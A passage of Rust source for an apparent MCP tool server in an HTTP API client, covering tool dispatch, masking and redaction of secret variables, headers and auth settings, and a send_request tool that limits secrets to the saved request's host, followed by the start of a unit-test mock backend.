            "Execute a live HTTP request either from a saved request_id or explicit method/url/headers/body, resolving {{variables}}.",
            json!({
                "request_id": { "type": "integer", "description": "Optional saved request ID to send" },
                "environment_id": { "type": "integer", "description": "Optional environment ID for {{var}} resolution" },
                "collection_id": { "type": "integer", "description": "Optional collection ID for {{var}} resolution" },
                "method": { "type": "string" },
                "url": { "type": "string" },
                "headers": { "description": "Array of {key,value} or object map of header names to values" },
                "body": { "type": "string" }
            }),
            &[],
        ));
    }

    tools
}

fn mask_variable(val: &mut Value) {
    if val
        .get("is_secret")
        .and_then(Value::as_bool)
        .unwrap_or(false)
    {
        if let Some(map) = val.as_object_mut() {
            map.insert("value".to_string(), Value::String(MASK.to_string()));
        }
    }
}

fn is_sensitive_header(name: &str) -> bool {
    let lower = name.trim().to_ascii_lowercase();
    SENSITIVE_HEADER_EXACT.contains(&lower.as_str())
        || SENSITIVE_HEADER_SUBSTRINGS
            .iter()
            .any(|sub| lower.contains(sub))
}

fn mask_header_value(v: &mut Value) {
    let is_empty_str = v.as_str().is_some_and(str::is_empty);
    if !v.is_null() && !is_empty_str {
        *v = Value::String(MASK.to_string());
    }
}

fn mask_headers(headers: &mut Value) {
    match headers {
        Value::Array(items) => {
            for item in items {
                let is_sensitive = item
                    .get("key")
                    .and_then(Value::as_str)
                    .is_some_and(is_sensitive_header);
                if is_sensitive {
                    if let Some(v) = item.get_mut("value") {
                        mask_header_value(v);
                    }
                }
            }
        }
        Value::Object(map) => {
            for (k, v) in map.iter_mut() {
                if is_sensitive_header(k) {
                    mask_header_value(v);
                }
            }
        }
        _ => {}
    }
}

fn mask_auth_config(auth_config: &mut Value) {
    if let Some(map) = auth_config.as_object_mut() {
        for (k, v) in map.iter_mut() {
            if !PUBLIC_AUTH_KEYS.contains(&k.as_str()) {
                let is_empty_str = v.as_str().is_some_and(str::is_empty);
                if !v.is_null() && !is_empty_str {
                    *v = Value::String(MASK.to_string());
                }
            }
        }
    }
}

fn mask_request(val: &mut Value) {
    if let Some(cfg) = val.get_mut("auth_config") {
        mask_auth_config(cfg);
    }
    if let Some(headers) = val.get_mut("headers") {
        mask_headers(headers);
    }
}

fn merge_masked_auth_config(incoming: &mut Value, existing: &Value) {
    let (Some(in_map), Some(ex_map)) = (incoming.as_object_mut(), existing.as_object()) else {
        return;
    };
    for (k, v) in in_map.iter_mut() {
        if v.as_str() == Some(MASK) {
            if let Some(orig) = ex_map.get(k) {
                *v = orig.clone();
            }
        }
    }
}

fn collect_existing_headers_by_key(existing: &Value) -> HashMap<String, Vec<Value>> {
    let mut by_key: HashMap<String, Vec<Value>> = HashMap::new();
    match existing {
        Value::Array(items) => {
            for item in items {
                let Some(k) = item.get("key").and_then(Value::as_str) else {
                    continue;
                };
                let lk = k.trim().to_ascii_lowercase();
                if lk.is_empty() {
                    continue;
                }
                let val = item.get("value").cloned().unwrap_or(Value::Null);
                by_key.entry(lk).or_default().push(val);
            }
        }
        Value::Object(map) => {
            for (k, v) in map {
                let lk = k.trim().to_ascii_lowercase();
                if lk.is_empty() {
                    continue;
                }
                by_key.entry(lk).or_default().push(v.clone());
            }
        }
        _ => {}
    }
    by_key
}

fn merge_masked_headers(incoming: &mut Value, existing: &Value) {
    let existing_by_key = collect_existing_headers_by_key(existing);
    if existing_by_key.is_empty() {
        return;
    }
    match incoming {
        Value::Array(items) => {
            let mut seen: HashMap<String, usize> = HashMap::new();
            for item in items {
                let Some(k) = item.get("key").and_then(Value::as_str) else {
                    continue;
                };
                let lk = k.trim().to_ascii_lowercase();
                if lk.is_empty() {
                    continue;
                }
                let idx = *seen.entry(lk.clone()).or_insert(0);
                *seen.get_mut(&lk).unwrap() += 1;
                if let Some(v) = item.get_mut("value") {
                    if v.as_str() == Some(MASK) {
                        if let Some(orig) = existing_by_key.get(&lk).and_then(|vals| vals.get(idx))
                        {
                            *v = orig.clone();
                        }
                    }
                }
            }
        }
        Value::Object(map) => {
            for (k, v) in map.iter_mut() {
                if v.as_str() == Some(MASK) {
                    let lk = k.trim().to_ascii_lowercase();
                    if let Some(orig) = existing_by_key.get(&lk).and_then(|vals| vals.first()) {
                        *v = orig.clone();
                    }
                }
            }
        }
        _ => {}
    }
}

fn mask_list(val: &mut Value, f: impl Fn(&mut Value)) {
    if let Some(arr) = val.as_array_mut() {
        for item in arr {
            f(item);
        }
    } else if let Some(arr) = val.get_mut("results").and_then(Value::as_array_mut) {
        for item in arr {
            f(item);
        }
    }
}

fn extract_items(val: &Value) -> &[Value] {
    if let Some(arr) = val.as_array() {
        arr.as_slice()
    } else if let Some(arr) = val.get("results").and_then(Value::as_array) {
        arr.as_slice()
    } else {
        &[]
    }
}

// ---------- Argument helpers ----------

fn req_u64(args: &Value, key: &str) -> Result<u64, String> {
    args.get(key)
        .and_then(Value::as_u64)
        .ok_or_else(|| format!("Missing or invalid integer argument: {key}"))
}

fn opt_u64(args: &Value, key: &str) -> Result<Option<u64>, String> {
    match args.get(key) {
        None | Some(Value::Null) => Ok(None),
        Some(v) => v
            .as_u64()
            .map(Some)
            .ok_or_else(|| format!("Invalid integer argument: {key}")),
    }
}

fn req_str<'a>(args: &'a Value, key: &str) -> Result<&'a str, String> {
    args.get(key)
        .and_then(Value::as_str)
        .ok_or_else(|| format!("Missing or invalid string argument: {key}"))
}

fn validate_method(raw: &str) -> Result<String, String> {
    let method = raw.trim().to_ascii_uppercase();
    if !ALLOWED_METHODS.contains(&method.as_str()) {
        return Err(format!("Unsupported HTTP method: {method}"));
    }
    Ok(method)
}

// ---------- Tool dispatch ----------

fn dispatch_tool(
    cfg: &McpConfig,
    backend: &dyn McpBackend,
    name: &str,
    args: &Value,
) -> Result<Value, (i64, String)> {
    let is_write = matches!(
        name,
        "create_collection"
            | "delete_collection"
            | "create_folder"
            | "delete_folder"
            | "create_request"
            | "update_request"
            | "delete_request"
            | "create_environment"
            | "delete_environment"
            | "upsert_variable"
            | "delete_variable"
    );
    if is_write && !cfg.allow_write {
        return Ok(tool_err(
            "Write tools are disabled. Enable allow_write in MCP settings to use this tool.",
        ));
    }
    if name == "send_request" && !cfg.allow_send {
        return Ok(tool_err(
            "send_request is disabled. Enable allow_send in MCP settings to use this tool.",
        ));
    }

    let result = match name {
        // --- Read tools ---
        "list_workspaces" => backend.api("GET", "/api/workspaces/", None),
        "list_collections" => req_u64(args, "workspace_id").and_then(|wid| {
            backend.api("GET", &format!("/api/collections/?workspace={wid}"), None)
        }),
        "list_folders" => req_u64(args, "collection_id")
            .and_then(|cid| backend.api("GET", &format!("/api/folders/?collection={cid}"), None)),
        "list_requests" => req_u64(args, "collection_id").and_then(|cid| {
            let mut val = backend.api("GET", &format!("/api/requests/?collection={cid}"), None)?;
            mask_list(&mut val, mask_request);
            Ok(val)
        }),
        "get_request" => req_u64(args, "request_id").and_then(|rid| {
            let mut val = backend.api("GET", &format!("/api/requests/{rid}/"), None)?;
            mask_request(&mut val);
            Ok(val)
        }),
        "list_environments" => req_u64(args, "workspace_id").and_then(|wid| {
            backend.api("GET", &format!("/api/environments/?workspace={wid}"), None)
        }),
        "list_variables" => (|| {
            let env_id = opt_u64(args, "environment_id")?;
            let col_id = opt_u64(args, "collection_id")?;
            let mut q = Vec::new();
            if let Some(cid) = col_id {
                q.push(format!("collection={cid}"));
            }
            if let Some(eid) = env_id {
                q.push(format!("environment={eid}"));
            }
            let path = if q.is_empty() {
                "/api/variables/".to_string()
            } else {
                format!("/api/variables/?{}", q.join("&"))
            };
            let mut val = backend.api("GET", &path, None)?;
            mask_list(&mut val, mask_variable);
            Ok(val)
        })(),
        "list_saved_responses" => req_u64(args, "collection_id").and_then(|cid| {
            backend.api(
                "GET",
                &format!("/api/saved-responses/?collection={cid}"),
                None,
            )
        }),
        "get_saved_response" => req_u64(args, "saved_response_id")
            .and_then(|srid| backend.api("GET", &format!("/api/saved-responses/{srid}/"), None)),

        // --- Write tools ---
        "create_collection" => (|| {
            let wid = req_u64(args, "workspace_id")?;
            let name = req_str(args, "name")?;
            backend.api(
                "POST",
                "/api/collections/",
                Some(json!({ "workspace": wid, "name": name })),
            )
        })(),
        "delete_collection" => req_u64(args, "collection_id")
            .and_then(|cid| backend.api("DELETE", &format!("/api/collections/{cid}/"), None)),
        "create_folder" => (|| {
            let cid = req_u64(args, "collection_id")?;
            let name = req_str(args, "name")?;
            let parent = opt_u64(args, "parent_id")?;
            let mut body = json!({
                "collection": cid,
                "name": name,
                "parent": parent,
            });
            if let Some(pos) = opt_u64(args, "position")? {
                body["position"] = json!(pos);
            }
            backend.api("POST", "/api/folders/", Some(body))
        })(),
        "delete_folder" => req_u64(args, "folder_id")
            .and_then(|fid| backend.api("DELETE", &format!("/api/folders/{fid}/"), None)),
        "create_request" => (|| {
            let cid = req_u64(args, "collection_id")?;
            let name = req_str(args, "name")?;
            let method = validate_method(req_str(args, "method")?)?;
            let url = req_str(args, "url")?;
            let folder = opt_u64(args, "folder_id")?;
            let mut body = json!({
                "collection": cid,
                "folder": folder,
                "name": name,
                "method": method,
                "url": url,
            });
            for field in [
                "params",
                "headers",
                "body_type",
                "body_raw",
                "body_fields",
                "auth_type",
                "auth_config",
                "position",
            ] {
                if let Some(v) = args.get(field) {
                    body[field] = v.clone();
                }
            }
            let mut val = backend.api("POST", "/api/requests/", Some(body))?;
            mask_request(&mut val);
            Ok(val)
        })(),
        "update_request" => (|| {
            let rid = req_u64(args, "request_id")?;
            let mut body = serde_json::Map::new();
            if args.get("folder_id").is_some() {
                body.insert("folder".to_string(), json!(opt_u64(args, "folder_id")?));
            }
            if let Some(v) = args.get("method") {
                let raw = v
                    .as_str()
                    .ok_or_else(|| "Invalid string argument: method".to_string())?;
                body.insert("method".to_string(), Value::String(validate_method(raw)?));
            }
            for field in [
                "name",
                "url",
                "params",
                "headers",
                "body_type",
                "body_raw",
                "body_fields",
                "auth_type",
                "auth_config",
                "position",
            ] {
                if let Some(v) = args.get(field) {
                    body.insert(field.to_string(), v.clone());
                }
            }
            if body.contains_key("auth_config") || body.contains_key("headers") {
                let existing = backend.api("GET", &format!("/api/requests/{rid}/"), None)?;
                if let Some(in_auth) = body.get_mut("auth_config") {
                    if let Some(ex_auth) = existing.get("auth_config") {
                        merge_masked_auth_config(in_auth, ex_auth);
                    }
                }
                if let Some(in_headers) = body.get_mut("headers") {
                    if let Some(ex_headers) = existing.get("headers") {
                        merge_masked_headers(in_headers, ex_headers);
                    }
                }
            }
            let mut val = backend.api(
                "PATCH",
                &format!("/api/requests/{rid}/"),
                Some(Value::Object(body)),
            )?;
            mask_request(&mut val);
            Ok(val)
        })(),
        "delete_request" => req_u64(args, "request_id")
            .and_then(|rid| backend.api("DELETE", &format!("/api/requests/{rid}/"), None)),
        "create_environment" => (|| {
            let wid = req_u64(args, "workspace_id")?;
            let name = req_str(args, "name")?;
            backend.api(
                "POST",
                "/api/environments/",
                Some(json!({ "workspace": wid, "name": name })),
            )
        })(),
        "delete_environment" => req_u64(args, "environment_id")
            .and_then(|eid| backend.api("DELETE", &format!("/api/environments/{eid}/"), None)),
        "upsert_variable" => tool_upsert_variable(backend, args),
        "delete_variable" => req_u64(args, "variable_id")
            .and_then(|vid| backend.api("DELETE", &format!("/api/variables/{vid}/"), None)),

        // --- Send tool ---
        "send_request" => tool_send_request(backend, args),

        other => return Err((-32602, format!("Unknown tool: {other}"))),
    };

    Ok(match result {
        Ok(val) => tool_ok(val),
        Err(msg) => tool_err(msg),
    })
}

fn tool_upsert_variable(backend: &dyn McpBackend, args: &Value) -> Result<Value, String> {
    let env_id = opt_u64(args, "environment_id")?;
    let col_id = opt_u64(args, "collection_id")?;
    if env_id.is_none() && col_id.is_none() {
        return Err("Provide either environment_id or collection_id.".to_string());
    }
    let key = req_str(args, "key")?.trim();
    if key.is_empty() {
        return Err("Variable key must not be empty.".to_string());
    }
    let value = req_str(args, "value")?;
    let is_secret_opt = match args.get("is_secret") {
        None | Some(Value::Null) => None,
        Some(v) => Some(
            v.as_bool()
                .ok_or_else(|| "Invalid boolean argument: is_secret".to_string())?,
        ),
    };

    let mut q = Vec::new();
    if let Some(cid) = col_id {
        q.push(format!("collection={cid}"));
    }
    if let Some(eid) = env_id {
        q.push(format!("environment={eid}"));
    }
    let existing = backend.api("GET", &format!("/api/variables/?{}", q.join("&")), None)?;
    let matched = extract_items(&existing).iter().find(|v| {
        v.get("key").and_then(Value::as_str) == Some(key)
            && v.get("environment").and_then(Value::as_u64) == env_id
            && v.get("collection").and_then(Value::as_u64) == col_id
    });

    let mut saved = if let Some(var) = matched {
        let vid = var
            .get("id")
            .and_then(Value::as_u64)
            .ok_or_else(|| "Existing variable is missing ID.".to_string())?;
        let mut patch = json!({ "key": key, "value": value });
        if let Some(sec) = is_secret_opt {
            patch["is_secret"] = json!(sec);
        }
        backend.api("PATCH", &format!("/api/variables/{vid}/"), Some(patch))?
    } else {
        let body = json!({
            "environment": env_id,
            "collection": col_id,
            "key": key,
            "value": value,
            "is_secret": is_secret_opt.unwrap_or(false),
        });
        backend.api("POST", "/api/variables/", Some(body))?
    };

    mask_variable(&mut saved);
    Ok(saved)
}

// ---------- Variable substitution & live send ----------

struct LoadedVar {
    value: String,
    is_secret: bool,
}

fn is_var_key_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'_' | b'.' | b'-')
}

/// Replaces `{{key}}` (allowing optional inner whitespace) using `vars`.
/// Leaves unknown placeholders unchanged; refuses to substitute masked `"********"` values
/// or secret variables when `allow_secrets` is false.
fn substitute_vars(
    text: &str,
    vars: &HashMap<String, LoadedVar>,
    allow_secrets: bool,
    secret_values: &mut Vec<String>,
) -> Result<String, String> {
    let bytes = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut i = 0;
    while i < bytes.len() {
        if i + 1 < bytes.len() && bytes[i] == b'{' && bytes[i + 1] == b'{' {
            if let Some(close_rel) = text[i + 2..].find("}}") {
                let raw_inner = &text[i + 2..i + 2 + close_rel];
                let key = raw_inner.trim();
                if !key.is_empty() && key.bytes().all(is_var_key_char) {
                    if let Some(var) = vars.get(key) {
                        if var.is_secret && !allow_secrets {
                            return Err(format!(
                                "Secret variable \"{key}\" can only be sent to the saved request's configured host and cannot be used in ad-hoc requests or cross-host URL overrides."
                            ));
                        }
                        if var.value == MASK {
                            return Err(format!(
                                "Secret variable \"{key}\" is masked and cannot be sent."
                            ));
                        }
                        if var.is_secret && !var.value.is_empty() {
                            secret_values.push(var.value.clone());
                        }
                        out.push_str(&var.value);
                    } else {
                        out.push_str(&text[i..i + 2 + close_rel + 2]);
                    }
                    i += 2 + close_rel + 2;
                    continue;
                }
            }
        }
        let ch = text[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    Ok(out)
}

fn load_vars_into(
    backend: &dyn McpBackend,
    query: &str,
    map: &mut HashMap<String, LoadedVar>,
) -> Result<(), String> {
    let res = backend.api("GET", &format!("/api/variables/?{query}"), None)?;
    for item in extract_items(&res) {
        let Some(key) = item.get("key").and_then(Value::as_str) else {
            continue;
        };
        let key = key.trim();
        if key.is_empty() {
            continue;
        }
        let val = item.get("value").and_then(Value::as_str).unwrap_or("");
        let is_secret = item
            .get("is_secret")
            .and_then(Value::as_bool)
            .unwrap_or(false);
        map.insert(
            key.to_string(),
            LoadedVar {
                value: val.to_string(),
                is_secret,
            },
        );
    }
    Ok(())
}

fn url_origin_key(
    raw: &str,
    vars: &HashMap<String, LoadedVar>,
) -> Option<(String, String, Option<u16>)> {
    let mut ignored = Vec::new();
    let resolved = substitute_vars(raw, vars, false, &mut ignored).ok()?;
    let parsed = reqwest::Url::parse(resolved.trim()).ok()?;
    if !matches!(parsed.scheme(), "http" | "https") {
        return None;
    }
    let host = parsed.host_str()?.to_ascii_lowercase();
    Some((
        parsed.scheme().to_string(),
        host,
        parsed.port_or_known_default(),
    ))
}

fn percent_encode(s: &str, space_as_plus: bool, lowercase: bool) -> String {
    const UPPER: &[u8; 16] = b"0123456789ABCDEF";
    const LOWER: &[u8; 16] = b"0123456789abcdef";
    let hex = if lowercase { LOWER } else { UPPER };
    let mut out = String::with_capacity(s.len());
    for &b in s.as_bytes() {
        if b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'~') {
            out.push(b as char);
        } else if space_as_plus && b == b' ' {
            out.push('+');
        } else {
            out.push('%');
            out.push(hex[(b >> 4) as usize] as char);
            out.push(hex[(b & 0x0f) as usize] as char);
        }
    }
    out
}

fn build_redaction_targets(raw_secrets: &[String]) -> Vec<String> {
    let mut targets = Vec::new();
    for secret in raw_secrets {
        if secret.len() < 4 || secret == MASK {
            continue;
        }
        if !targets.contains(secret) {
            targets.push(secret.clone());
        }
        for variant in [
            percent_encode(secret, false, false),
            percent_encode(secret, false, true),
            percent_encode(secret, true, false),
            percent_encode(secret, true, true),
        ] {
            if variant != *secret && variant.len() >= 4 && !targets.contains(&variant) {
                targets.push(variant);
            }
        }
    }
    targets.sort_by_key(|s| std::cmp::Reverse(s.len()));
    targets
}

fn redact_str(text: &str, targets: &[String]) -> String {
    if targets.is_empty() {
        return text.to_string();
    }
    let mut out = text.to_string();
    for secret in targets {
        if out.contains(secret.as_str()) {
            out = out.replace(secret.as_str(), REDACTED);
        }
    }
    out
}

fn redact_response(resp: &mut Value, targets: &[String]) {
    if targets.is_empty() {
        return;
    }
    if let Some(body) = resp.get("body").and_then(Value::as_str) {
        let redacted = redact_str(body, targets);
        if redacted != body {
            resp["body"] = Value::String(redacted);
        }
    }
    if let Some(headers) = resp.get_mut("headers") {
        match headers {
            Value::Array(items) => {
                for item in items {
                    if let Some(val) = item.get("value").and_then(Value::as_str) {
                        let redacted = redact_str(val, targets);
                        if redacted != val {
                            item["value"] = Value::String(redacted);
                        }
                    }
                }
            }
            Value::Object(map) => {
                for v in map.values_mut() {
                    if let Some(val) = v.as_str() {
                        let redacted = redact_str(val, targets);
                        if redacted != val {
                            *v = Value::String(redacted);
                        }
                    }
                }
            }
            _ => {}
        }
    }
}

fn record_sensitive_header_secret(name: &str, value: &str, secret_values: &mut Vec<String>) {
    if !is_sensitive_header(name) || value.is_empty() {
        return;
    }
    let lower = name.trim().to_ascii_lowercase();
    if matches!(lower.as_str(), "authorization" | "proxy-authorization") {
        if let Some((scheme, rest)) = value.split_once(' ') {
            let trimmed = rest.trim();
            if !trimmed.is_empty()
                && matches!(
                    scheme.to_ascii_lowercase().as_str(),
                    "bearer" | "basic" | "token" | "apikey" | "digest"
                )
            {
                secret_values.push(trimmed.to_string());
                return;
            }
        }
    }
    secret_values.push(value.to_string());
}

fn parse_headers_arg(val: &Value) -> Result<Vec<(String, String)>, String> {
    match val {
        Value::Null => Ok(Vec::new()),
        Value::Array(items) => {
            let mut out = Vec::new();
            for item in items {
                if item.get("enabled").and_then(Value::as_bool) == Some(false) {
                    continue;
                }
                let k = item.get("key").and_then(Value::as_str).unwrap_or("").trim();
                if k.is_empty() {
                    continue;
                }
                let v = item.get("value").and_then(Value::as_str).unwrap_or("");
                out.push((k.to_string(), v.to_string()));
            }
            Ok(out)
        }
        Value::Object(map) => {
            let mut out = Vec::new();
            for (k, v) in map {
                let k = k.trim();
                if k.is_empty() {
                    continue;
                }
                let val_str = match v {
                    Value::String(s) => s.clone(),
                    other => other.to_string(),
                };
                out.push((k.to_string(), val_str));
            }
            Ok(out)
        }
        _ => Err("Invalid headers argument: expected array of {key,value} or object.".to_string()),
    }
}

fn tool_send_request(backend: &dyn McpBackend, args: &Value) -> Result<Value, String> {
    let request_id = opt_u64(args, "request_id")?;
    let env_id = opt_u64(args, "environment_id")?;
    let mut col_id = opt_u64(args, "collection_id")?;

    let saved_req = match request_id {
        Some(rid) => {
            let r = backend.api("GET", &format!("/api/requests/{rid}/"), None)?;
            if col_id.is_none() {
                col_id = r.get("collection").and_then(Value::as_u64);
            }
            Some(r)
        }
        None => None,
    };

    // Collection vars first, then environment vars override.
    let mut vars = HashMap::new();
    if let Some(cid) = col_id {
        load_vars_into(backend, &format!("collection={cid}"), &mut vars)?;
    }
    if let Some(eid) = env_id {
        load_vars_into(backend, &format!("environment={eid}"), &mut vars)?;
    }
    let mut secret_values: Vec<String> = Vec::new();

    // Collect non-public secret strings from saved auth_config for response redaction.
    if let Some(auth_map) = saved_req
        .as_ref()
        .and_then(|r| r.get("auth_config"))
        .and_then(Value::as_object)
    {
        for (k, v) in auth_map {
            if !PUBLIC_AUTH_KEYS.contains(&k.as_str()) {
                if let Some(s) = v.as_str() {
                    if !s.is_empty() && s != MASK {
                        secret_values.push(s.to_string());
                    }
                }
            }
        }
    }

    let raw_method = match args.get("method").and_then(Value::as_str) {
        Some(m) => m,
        None => saved_req
            .as_ref()
            .and_then(|r| r.get("method"))
            .and_then(Value::as_str)
            .ok_or_else(|| "Missing method (provide request_id or explicit method).".to_string())?,
    };
    let method = validate_method(raw_method)?;

    let override_url = args.get("url").and_then(Value::as_str);
    let saved_url = saved_req
        .as_ref()
        .and_then(|r| r.get("url"))
        .and_then(Value::as_str);

    // Only resolve secret variables for saved requests sent to their configured host/origin.
    let allow_secrets = match (saved_url, override_url) {
        (None, _) => false,
        (Some(_), None) => true,
        (Some(s_url), Some(o_url)) => {
            match (url_origin_key(s_url, &vars), url_origin_key(o_url, &vars)) {
                (Some(a), Some(b)) => a == b,
                _ => false,
            }
        }
    };

    let raw_url = match override_url {
        Some(u) => u,
        None => saved_url
            .ok_or_else(|| "Missing url (provide request_id or explicit url).".to_string())?,
    };
    let resolved_url = substitute_vars(raw_url, &vars, allow_secrets, &mut secret_values)?;
    let mut parsed_url = reqwest::Url::parse(resolved_url.trim())
        .map_err(|e| format!("Invalid URL \"{resolved_url}\": {e}"))?;
    if !matches!(parsed_url.scheme(), "http" | "https") {
        return Err("Only http and https URLs are supported.".to_string());
    }

    // Apply enabled params from saved request when URL was not explicitly overridden.
    if args.get("url").is_none() {
        if let Some(params) = saved_req
            .as_ref()
            .and_then(|r| r.get("params"))
            .and_then(Value::as_array)
        {
            let mut pairs = Vec::new();
            for p in params {
                if p.get("enabled").and_then(Value::as_bool) == Some(false) {
                    continue;
                }
                let k = p.get("key").and_then(Value::as_str).unwrap_or("");
                let rk = substitute_vars(k, &vars, allow_secrets, &mut secret_values)?;
                if rk.trim().is_empty() {
                    continue;
                }
                let v = p.get("value").and_then(Value::as_str).unwrap_or("");
                let rv = substitute_vars(v, &vars, allow_secrets, &mut secret_values)?;
                pairs.push((rk.trim().to_string(), rv));
            }
            if !pairs.is_empty() {
                let mut q = parsed_url.query_pairs_mut();
                for (k, v) in pairs {
                    q.append_pair(&k, &v);
                }
            }
        }
    }
    let final_url = parsed_url.to_string();

    // Headers: explicit override or saved request headers.
    let raw_headers = match args.get("headers") {
        Some(h) => parse_headers_arg(h)?,
        None => match saved_req.as_ref().and_then(|r| r.get("headers")) {
            Some(h) => parse_headers_arg(h)?,
            None => Vec::new(),
        },
    };
    let mut headers = Vec::with_capacity(raw_headers.len());
    for (k, v) in raw_headers {
        let rk = substitute_vars(&k, &vars, allow_secrets, &mut secret_values)?;
        let rv = substitute_vars(&v, &vars, allow_secrets, &mut secret_values)?;
        let trimmed_k = rk.trim();
        if !trimmed_k.is_empty() {
            record_sensitive_header_secret(trimmed_k, &rv, &mut secret_values);
            headers.push((trimmed_k.to_string(), rv));
        }
    }

    // Apply saved request auth if no explicit Authorization header is present.
    let has_auth = headers
        .iter()
        .any(|(k, _)| k.eq_ignore_ascii_case("authorization"));
    if !has_auth {
        if let Some(r) = saved_req.as_ref() {
            let auth_type = r.get("auth_type").and_then(Value::as_str).unwrap_or("none");
            let auth_cfg = r.get("auth_config").unwrap_or(&Value::Null);
            match auth_type {
                "bearer" => {
                    let raw_tok = auth_cfg.get("token").and_then(Value::as_str).unwrap_or("");
                    if raw_tok == MASK {
                        return Err("Auth token is masked and cannot be sent.".to_string());
                    }
                    let tok = substitute_vars(raw_tok, &vars, allow_secrets, &mut secret_values)?;
                    if !tok.is_empty() {
                        secret_values.push(tok.clone());
                        headers.push(("Authorization".to_string(), format!("Bearer {tok}")));
                    }
                }
                "basic" => {
                    let raw_user = auth_cfg
                        .get("username")
                        .and_then(Value::as_str)
                        .unwrap_or("");
                    let raw_pass = auth_cfg
                        .get("password")
                        .and_then(Value::as_str)
                        .unwrap_or("");
                    if raw_pass == MASK {
                        return Err("Auth password is masked and cannot be sent.".to_string());
                    }
                    let user = substitute_vars(raw_user, &vars, allow_secrets, &mut secret_values)?;
                    let pass = substitute_vars(raw_pass, &vars, allow_secrets, &mut secret_values)?;
                    if !pass.is_empty() {
                        secret_values.push(pass.clone());
                    }
                    let encoded = BASE64.encode(format!("{user}:{pass}").as_bytes());
                    secret_values.push(encoded.clone());
                    headers.push(("Authorization".to_string(), format!("Basic {encoded}")));
                }
                _ => {}
            }
        }
    }

    // Body: explicit override or derived from saved request.
    let body = match args.get("body") {
        Some(Value::Null) => None,
        Some(Value::String(s)) => Some(substitute_vars(
            s,
            &vars,
            allow_secrets,
            &mut secret_values,
        )?),
        Some(_) => return Err("Invalid body argument: expected string.".to_string()),
        None => match saved_req.as_ref() {
            Some(r) => {
                let body_type = r.get("body_type").and_then(Value::as_str).unwrap_or("none");
                match body_type {
                    "raw" => {
                        let raw = r.get("body_raw").and_then(Value::as_str).unwrap_or("");
                        if raw.is_empty() {
                            None
                        } else {
                            Some(substitute_vars(
                                raw,
                                &vars,
                                allow_secrets,
                                &mut secret_values,
                            )?)
                        }
                    }
                    "urlencoded" => {
                        let fields = r
                            .get("body_fields")
                            .and_then(Value::as_array)
                            .cloned()
                            .unwrap_or_default();
                        let mut encoded_pairs = Vec::new();
                        for f in &fields {
                            if f.get("enabled").and_then(Value::as_bool) == Some(false) {
                                continue;
                            }
                            let k = substitute_vars(
                                f.get("key").and_then(Value::as_str).unwrap_or(""),
                                &vars,
                                allow_secrets,
                                &mut secret_values,
                            )?;
                            if k.trim().is_empty() {
                                continue;
                            }
                            let v = substitute_vars(
                                f.get("value").and_then(Value::as_str).unwrap_or(""),
                                &vars,
                                allow_secrets,
                                &mut secret_values,
                            )?;
                            encoded_pairs.push((k.trim().to_string(), v));
                        }
                        if encoded_pairs.is_empty() {
                            None
                        } else {
                            let mut serializer = reqwest::Url::parse("http://localhost").unwrap();
                            {
                                let mut qp = serializer.query_pairs_mut();
                                for (k, v) in encoded_pairs {
                                    qp.append_pair(&k, &v);
                                }
                            }
                            Some(serializer.query().unwrap_or("").to_string())
                        }
                    }
                    _ => None,
                }
            }
            None => None,
        },
    };

    let redaction_targets = build_redaction_targets(&secret_values);
    match backend.send_http(&method, &final_url, headers, body) {
        Ok(mut resp) => {
            redact_response(&mut resp, &redaction_targets);
            let status = resp.get("status").and_then(Value::as_u64).map(|s| s as u16);
            backend.log_console(&method, &final_url, status, "MCP send_request");
            Ok(resp)
        }
        Err(err) => {
            let safe_err = redact_str(&err, &redaction_targets);
            backend.log_console(&method, &final_url, None, &format!("MCP error: {safe_err}"));
            Err(safe_err)
        }
    }
}

// ---------- Unit tests ----------

#[cfg(test)]
mod tests {
    use super::*;

    struct MockBackend {
        variables: Mutex<Vec<Value>>,
        requests: Mutex<Vec<Value>>,
        saved_responses: Mutex<Vec<Value>>,
        next_var_id: Mutex<u64>,
        api_calls: Mutex<Vec<(String, String, Option<Value>)>>,
        sent_calls: Mutex<Vec<(String, String, Vec<(String, String)>, Option<String>)>>,
        mock_http_response: Mutex<Value>,
        logs: Mutex<Vec<(String, String, Option<u16>, String)>>,
    }

    impl MockBackend {
        fn new() -> Self {
            Self {
                variables: Mutex::new(vec![
                    json!({
                        "id": 1,
                        "environment": null,
                        "collection": 10,
                        "key": "baseUrl",
                        "value": "https://api.example.test",
                        "is_secret": false,
                    }),
                    json!({
                        "id": 2,
                        "environment": 20,
                        "collection": null,
                        "key": "baseUrl",
                        "value": "https://env.example.test",
                        "is_secret": false,
                    }),
                    json!({
                        "id": 3,
                        "environment": 20,
                        "collection": null,
                        "key": "apiKey",
                        "value": "super-secret-value",
                        "is_secret": true,
                    }),
                    json!({
                        "id": 4,
                        "environment": 21,
                        "collection": null,
                        "key": "apiKey",
                        "value": "********",
                        "is_secret": true,
                    }),
                ]),
                requests: Mutex::new(vec![json!({
                    "id": 100,
                    "collection": 10,
                    "folder": null,
                    "name": "Auth Check",
                    "method": "POST",
                    "url": "{{baseUrl}}/v1/check",
                    "params": [{ "key": "env", "value": "test", "enabled": true }],
                    "headers": [{ "key": "X-Api-Key", "value": "{{ apiKey }}", "enabled": true }],
                    "body_type": "raw",
                    "body_raw": "{\"hello\":\"world\"}",
                    "body_fields": [],
                    "auth_type": "apikey",
                    "auth_config": {
                        "type": "apikey",
                        "in": "header",
                        "add_to": "header",
                        "prefix": "Token",
                        "username": "alice",
                        "token": "raw-token-123",
                        "password": "pw-456",
                        "custom_secret": "xyz"
                    },
                })]),
                saved_responses: Mutex::new(vec![
                    json!({
                        "id": 200,
                        "request": 100,
                        "collection": 10,
                        "name": "OK Response",
                        "status": 200,
                        "body": "{\"ok\":true}",
                    }),
                    json!({
                        "id": 201,
                        "request": 100,
                        "collection": 11,
                        "name": "Other Collection",
                        "status": 404,
                        "body": "{\"error\":\"not found\"}",
                    }),
                ]),
                next_var_id: Mutex::new(50),
                api_calls: Mutex::new(Vec::new()),
                sent_calls: Mutex::new(Vec::new()),
                mock_http_response: Mutex::new(json!({
                    "status": 200,
                    "statusText": "OK",
                    "body": "{\"ok\":true}",
                })),
                logs: Mutex::new(Vec::new()),
            }
        }
    }

    impl McpBackend for MockBackend {
        fn api(&self, method: &str, path: &str, body: Option<Value>) -> Result<Value, String> {
            self.api_calls.lock().unwrap().push((
                method.to_string(),
                path.to_string(),
                body.clone(),
            ));
